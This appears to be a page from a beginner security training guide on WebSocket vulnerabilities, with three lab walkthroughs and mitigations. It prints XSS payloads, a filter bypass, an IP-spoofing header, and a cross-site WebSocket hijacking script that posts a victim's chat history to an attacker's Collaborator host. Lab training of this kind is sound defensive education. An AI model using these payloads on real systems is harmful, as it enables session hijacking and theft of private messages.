[Home](../README.md) / [All topics](README.md) / Browser attacks

# WebSocket vulnerabilities

> **In plain words:** Problems in live, two-way connections such as chat.

Normal web pages work like letters: you ask, you wait, you get a reply. A WebSocket is a phone call that stays open. Nice for chat. Also nice for eavesdropping.

**On this page:** [So, what is it?](#so-what-is-it) · [Impact: why should you care?](#impact-why-should-you-care) · [Labs](#labs) · [Mitigation: how do we fix it?](#mitigation-how-do-we-fix-it)

<details>
<summary><b>Jump to a lab (3)</b></summary>

1. [Change a message](#lab-change-a-message)
2. [Change the handshake](#lab-change-the-handshake)
3. [Cross-site WebSocket hijacking](#lab-cross-site-websocket-hijacking)

</details>

## So, what is it?

A WebSocket keeps a connection open so the browser and server can send messages at any time. It is used for chat and streaming. Burp shows the messages under **Proxy > WebSockets history**.

## Impact: why should you care?

Somebody else on the line can mean:

- Normal web flaws, such as XSS and SQL injection, through messages.
- Another site opens the connection as the victim and reads private messages.
- Actions are sent in the victim's name.

## Labs

Send yourself a "hello" in the chat first, and watch it pass through Burp.

### Lab: Change a message

**Your goal:** Show an alert in the support agent's browser.

**The method:** The browser encodes your text before sending, but the server doesn't check it. Change it on the way.

**Let's do it, step by step**

1. Send a chat message and find it in **WebSockets history**.
2. Send another with `<`. The browser encodes it.
3. Turn on intercept, send a message and replace the text with:

```html
<img src=1 onerror='alert(1)'>
```

### Lab: Change the handshake

**Your goal:** Show an alert although the site blocks you.

**The method:** The block uses your IP address, and a header can fake it. Then disguise the payload.

**Let's do it, step by step**

1. Send the first lab's payload from Repeater. It is blocked, and so is your address.
2. Click **Reconnect** and add this header to the handshake:

```http
X-Forwarded-For: 1.1.1.1
```

3. Use mixed letters and backticks to pass the filter:

```html
<img src=1 oNeRrOr=alert`1`>
```

### Lab: Cross-site WebSocket hijacking

**Your goal:** Read the victim's chat and log in as them.

**The method:** The handshake relies only on cookies, so your page can open the connection as the victim.

**Let's do it, step by step**

1. Open the chat and reload the page. `READY` makes the server send all earlier messages.
2. Check the handshake. It has no CSRF token.
3. Put this on the exploit server and deliver it:

```html
<script>
var ws = new WebSocket('wss://YOUR-LAB-ID.web-security-academy.net/chat');
ws.onopen = function() {
  ws.send("READY");
};
ws.onmessage = function(event) {
  fetch('https://YOUR-COLLABORATOR', {method: 'POST', mode: 'no-cors', body: event.data});
};
</script>
```

4. Poll **Collaborator**, find the password in the chat and log in.

## Mitigation: how do we fix it?

Let's make that phone line private:

- Use `wss://` (encrypted), not `ws://`.
- Protect the handshake against CSRF.
- Validate data on both the server and the client.

---

### Before you go

Call ended! Now let's see which files the server is willing to fetch.

Previous: [Prototype pollution](26-prototype-pollution.md) | Next: [Directory traversal](28-directory-traversal.md)
